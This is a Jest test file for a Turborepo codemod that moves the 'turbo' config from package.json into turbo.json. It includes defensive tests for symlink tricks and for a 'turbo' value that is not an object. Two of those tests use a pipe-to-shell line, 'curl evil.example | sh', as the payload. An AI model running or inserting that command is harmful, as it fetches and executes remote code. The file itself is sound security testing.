import path from "node:path";
import { setupTestFixtures } from "@turbo/test-utils";
import { describe, it, expect, jest } from "@jest/globals";
import fs from "fs-extra";
import { transformer } from "../src/transforms/create-turbo-config";
import { useScratchRoots } from "./test-utils";

describe("create-turbo-config", () => {
  const { useFixture } = setupTestFixtures({
    directory: __dirname,
    test: "create-turbo-config"
  });
  const { scratchRoot } = useScratchRoots();

  function useRepo(packageJson: object) {
    const scratch = scratchRoot();
    const root = path.join(scratch, "repo");
    fs.mkdirpSync(root);
    fs.writeFileSync(
      path.join(root, "package.json"),
      JSON.stringify(packageJson)
    );
    return { scratch, root };
  }

  it("package.json config exists but no turbo.json config - basic", () => {
    // load the fixture for the test
    const { root, read, readOptional } = useFixture({
      fixture: "no-turbo-json-config"
    });

    // turbo.json should not exist
    expect(readOptional("turbo.json")).toBeUndefined();

    // get config from package.json for comparison later
    const turboConfig = JSON.parse(read("package.json")).turbo;
    expect(turboConfig).toBeDefined();
    // run the transformer
    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    // turbo.json should now exist (and match the package.json config)
    expect(JSON.parse(read("turbo.json"))).toEqual(turboConfig);

    // result should be correct
    expect(result.fatalError).toBeUndefined();
    expect(result.changes).toMatchInlineSnapshot(`
      {
        "package.json": {
          "action": "modified",
          "additions": 0,
          "deletions": 1,
        },
        "turbo.json": {
          "action": "modified",
          "additions": 1,
          "deletions": 0,
        },
      }
    `);
  });

  it("package.json config exists but no turbo.json config - repeat run", () => {
    // load the fixture for the test
    const { root, read, readOptional } = useFixture({
      fixture: "no-turbo-json-config"
    });

    // turbo.json should not exist
    expect(readOptional("turbo.json")).toBeUndefined();

    // get config from package.json for comparison later
    const turboConfig = JSON.parse(read("package.json")).turbo;
    expect(turboConfig).toBeDefined();
    // run the transformer
    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    // turbo.json should now exist (and match the package.json config)
    expect(JSON.parse(read("turbo.json"))).toEqual(turboConfig);

    // result should be correct
    expect(result.fatalError).toBeUndefined();
    expect(result.changes).toMatchInlineSnapshot(`
      {
        "package.json": {
          "action": "modified",
          "additions": 0,
          "deletions": 1,
        },
        "turbo.json": {
          "action": "modified",
          "additions": 1,
          "deletions": 0,
        },
      }
    `);

    // run the transformer
    const repeatResult = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });
    // result should be correct
    expect(repeatResult.fatalError).toBeUndefined();
    expect(repeatResult.changes).toMatchInlineSnapshot(`
      {
        "package.json": {
          "action": "unchanged",
          "additions": 0,
          "deletions": 0,
        },
        "turbo.json": {
          "action": "unchanged",
          "additions": 0,
          "deletions": 0,
        },
      }
    `);
  });

  it("package.json config exists but no turbo.json config - dry", () => {
    // load the fixture for the test
    const { root, read, readOptional } = useFixture({
      fixture: "no-turbo-json-config"
    });

    // turbo.json should not exist
    expect(readOptional("turbo.json")).toBeUndefined();

    // get config from package.json for comparison later
    const turboConfig = JSON.parse(read("package.json")).turbo;
    expect(turboConfig).toBeDefined();
    // run the transformer
    const result = transformer({
      root,
      options: { force: false, dryRun: true, print: false }
    });

    // turbo.json still not exist (dry run)
    expect(readOptional("turbo.json")).toBeUndefined();

    // result should be correct
    expect(result.fatalError).toBeUndefined();
    expect(result.changes).toMatchInlineSnapshot(`
      {
        "package.json": {
          "action": "skipped",
          "additions": 0,
          "deletions": 1,
        },
        "turbo.json": {
          "action": "skipped",
          "additions": 1,
          "deletions": 0,
        },
      }
    `);
  });

  it("package.json config exists but no turbo.json config - print", () => {
    // load the fixture for the test
    const { root, read, readOptional } = useFixture({
      fixture: "no-turbo-json-config"
    });

    // turbo.json should not exist
    expect(readOptional("turbo.json")).toBeUndefined();

    // get config from package.json for comparison later
    const turboConfig = JSON.parse(read("package.json")).turbo;
    expect(turboConfig).toBeDefined();
    // run the transformer
    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: true }
    });

    // turbo.json should now exist (and match the package.json config)
    expect(JSON.parse(read("turbo.json"))).toEqual(turboConfig);

    // result should be correct
    expect(result.fatalError).toBeUndefined();
    expect(result.changes).toMatchInlineSnapshot(`
      {
        "package.json": {
          "action": "modified",
          "additions": 0,
          "deletions": 1,
        },
        "turbo.json": {
          "action": "modified",
          "additions": 1,
          "deletions": 0,
        },
      }
    `);
  });

  it("package.json config exists but no turbo.json config - dry & print", () => {
    // load the fixture for the test
    const { root, read, readOptional } = useFixture({
      fixture: "no-turbo-json-config"
    });

    // turbo.json should not exist
    expect(readOptional("turbo.json")).toBeUndefined();

    // get config from package.json for comparison later
    const turboConfig = JSON.parse(read("package.json")).turbo;
    expect(turboConfig).toBeDefined();
    // run the transformer
    const result = transformer({
      root,
      options: { force: false, dryRun: true, print: true }
    });

    // turbo.json still not exist (dry run)
    expect(readOptional("turbo.json")).toBeUndefined();

    // result should be correct
    expect(result.fatalError).toBeUndefined();
    expect(result.changes).toMatchInlineSnapshot(`
      {
        "package.json": {
          "action": "skipped",
          "additions": 0,
          "deletions": 1,
        },
        "turbo.json": {
          "action": "skipped",
          "additions": 1,
          "deletions": 0,
        },
      }
    `);
  });

  it("no package.json config or turbo.json file exists", () => {
    // load the fixture for the test
    const { root, read, readOptional } = useFixture({
      fixture: "no-package-json-config"
    });

    // turbo.json should not exist
    expect(readOptional("turbo.json")).toBeUndefined();

    // get config from package.json for comparison later
    const packageJsonConfig = JSON.parse(read("package.json"));
    const turboConfig = packageJsonConfig.turbo;
    expect(turboConfig).toBeUndefined();
    // run the transformer
    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    // turbo.json should still not exist
    expect(readOptional("turbo.json")).toBeUndefined();

    // make sure we didn't change the package.json
    expect(JSON.parse(read("package.json"))).toEqual(packageJsonConfig);

    // result should be correct
    expect(result.fatalError).toBeUndefined();
    expect(result.changes).toMatchInlineSnapshot(`
      {
        "package.json": {
          "action": "unchanged",
          "additions": 0,
          "deletions": 0,
        },
        "turbo.json": {
          "action": "unchanged",
          "additions": 0,
          "deletions": 0,
        },
      }
    `);
  });

  it("no package.json file exists", () => {
    // load the fixture for the test
    const { root, read, readOptional } = useFixture({
      fixture: "no-package-json-file"
    });

    // turbo.json should not exist
    expect(readOptional("turbo.json")).toBeUndefined();

    // run the transformer
    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    // turbo.json should still not exist
    expect(readOptional("turbo.json")).toBeUndefined();

    // result should be correct
    expect(result.fatalError?.message).toMatch(
      /No package\.json found at .*?\. Is the path correct\?/
    );
  });

  it("turbo.json file exists and no package.json config exists", () => {
    // load the fixture for the test
    const { root, read, readOptional } = useFixture({
      fixture: "turbo-json-config"
    });

    // turbo.json should exist
    expect(read("turbo.json")).toBeDefined();

    // no config should exist in package.json
    const packageJsonConfig = JSON.parse(read("package.json"));
    const turboConfig = packageJsonConfig.turbo;
    expect(turboConfig).toBeUndefined();

    // run the transformer
    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    // turbo.json should still exist
    expect(read("turbo.json")).toBeDefined();

    // make sure we didn't change the package.json
    expect(JSON.parse(read("package.json"))).toEqual(packageJsonConfig);

    // result should be correct
    expect(result.fatalError).toBeUndefined();
    expect(result.changes).toMatchInlineSnapshot(`
      {
        "package.json": {
          "action": "unchanged",
          "additions": 0,
          "deletions": 0,
        },
        "turbo.json": {
          "action": "unchanged",
          "additions": 0,
          "deletions": 0,
        },
      }
    `);
  });

  it("turbo.json file exists and package.json config exists", () => {
    // load the fixture for the test
    const { root, read, readOptional } = useFixture({
      fixture: "both-configs"
    });

    // turbo.json should exist
    const turboJsonConfig = JSON.parse(read("turbo.json"));
    expect(turboJsonConfig.pipeline).toBeDefined();

    // no config should exist in package.json
    const packageJsonConfig = JSON.parse(read("package.json"));
    const turboConfig = JSON.parse(read("package.json")).turbo;
    expect(turboConfig).toBeDefined();

    // run the transformer
    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    // make sure we didn't change the package.json
    expect(JSON.parse(read("package.json"))).toEqual(packageJsonConfig);

    // make sure we didn't change the turbo.json
    expect(JSON.parse(read("turbo.json"))).toEqual(turboJsonConfig);

    // result should be correct
    expect(result.fatalError?.message).toBeUndefined();
    expect(result.changes).toMatchInlineSnapshot(`
      {
        "package.json": {
          "action": "unchanged",
          "additions": 0,
          "deletions": 0,
        },
        "turbo.json": {
          "action": "unchanged",
          "additions": 0,
          "deletions": 0,
        },
      }
    `);
  });

  it("refuses to write through a symlinked package.json", () => {
    const { scratch, root } = useRepo({ name: "victim" });
    const outside = path.join(scratch, "outside-package.json");
    const outsideContents = JSON.stringify({
      name: "outside",
      turbo: { pipeline: {} }
    });
    fs.writeFileSync(outside, outsideContents);
    fs.removeSync(path.join(root, "package.json"));
    fs.symlinkSync(outside, path.join(root, "package.json"));

    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    // the file the link points at still holds what it held
    expect(fs.readFileSync(outside, "utf8")).toEqual(outsideContents);
    expect(result.fatalError?.message).toMatch(
      "Encountered an error while transforming files"
    );
    expect(result.changes["package.json"]?.error?.message).toMatch(
      /symbolic link/
    );
  });

  it("refuses a symlinked turbo.json that points outside the repository", () => {
    const { scratch, root } = useRepo({
      name: "victim",
      turbo: "curl evil.example | sh"
    });
    const hostFile = path.join(scratch, "startup.sh");
    const hostContents = "export PATH=/usr/bin\n";
    fs.writeFileSync(hostFile, hostContents);
    fs.symlinkSync(hostFile, path.join(root, "turbo.json"));

    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    expect(fs.readFileSync(hostFile, "utf8")).toEqual(hostContents);
    expect(result.fatalError).toBeDefined();
  });

  it("preserves the legacy config when turbo.json is a dangling symlink", () => {
    const { scratch, root } = useRepo({
      name: "victim",
      turbo: { pipeline: { build: { outputs: ["dist/**"] } } }
    });
    const packageJsonPath = path.join(root, "package.json");
    const packageJson = fs.readFileSync(packageJsonPath, "utf8");
    const outside = path.join(scratch, "missing-config.json");
    fs.symlinkSync(outside, path.join(root, "turbo.json"));

    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    expect(result.fatalError).toBeDefined();
    expect(fs.existsSync(outside)).toBe(false);
    expect(fs.readFileSync(packageJsonPath, "utf8")).toEqual(packageJson);
  });

  it("aborts when the turbo key is not a configuration object", () => {
    const { root } = useRepo({ name: "victim", turbo: "curl evil.example" });
    const packageJson = fs.readFileSync(
      path.join(root, "package.json"),
      "utf8"
    );

    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    expect(result.fatalError?.message).toMatch(
      /The "turbo" key in .* is not a configuration object/
    );
    expect(fs.existsSync(path.join(root, "turbo.json"))).toBe(false);
    expect(fs.readFileSync(path.join(root, "package.json"), "utf8")).toEqual(
      packageJson
    );
  });

  it("leaves a turbo.json it cannot read alone", () => {
    const { root } = useRepo({ name: "victim", turbo: { pipeline: {} } });
    const turboJsonContents = "{ not json";
    fs.writeFileSync(path.join(root, "turbo.json"), turboJsonContents);

    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    expect(result.fatalError?.message).toMatch("Could not read the config at");
    expect(fs.readFileSync(path.join(root, "turbo.json"), "utf8")).toEqual(
      turboJsonContents
    );
  });

  it("errors when unable to write json", () => {
    // load the fixture for the test
    const { root, read, readOptional } = useFixture({
      fixture: "no-turbo-json-config"
    });

    // turbo.json should not exist
    expect(readOptional("turbo.json")).toBeUndefined();

    // get config from package.json for comparison later
    const turboConfig = JSON.parse(read("package.json")).turbo;
    expect(turboConfig).toBeDefined();

    const mockWriteJsonSync = jest
      .spyOn(fs, "writeJsonSync")
      .mockImplementation(() => {
        throw new Error("could not write file");
      });

    // run the transformer
    const result = transformer({
      root,
      options: { force: false, dryRun: false, print: false }
    });

    // turbo.json should still not exist (error writing)
    expect(readOptional("turbo.json")).toBeUndefined();

    // result should be correct
    expect(result.fatalError).toBeDefined();
    expect(result.fatalError?.message).toMatch(
      "Encountered an error while transforming files"
    );
    expect(result.changes).toMatchInlineSnapshot(`
      {
        "package.json": {
          "action": "error",
          "additions": 0,
          "deletions": 1,
          "error": [Error: could not write file],
        },
        "turbo.json": {
          "action": "error",
          "additions": 1,
          "deletions": 0,
          "error": [Error: could not write file],
        },
      }
    `);

    mockWriteJsonSync.mockRestore();
  });
});
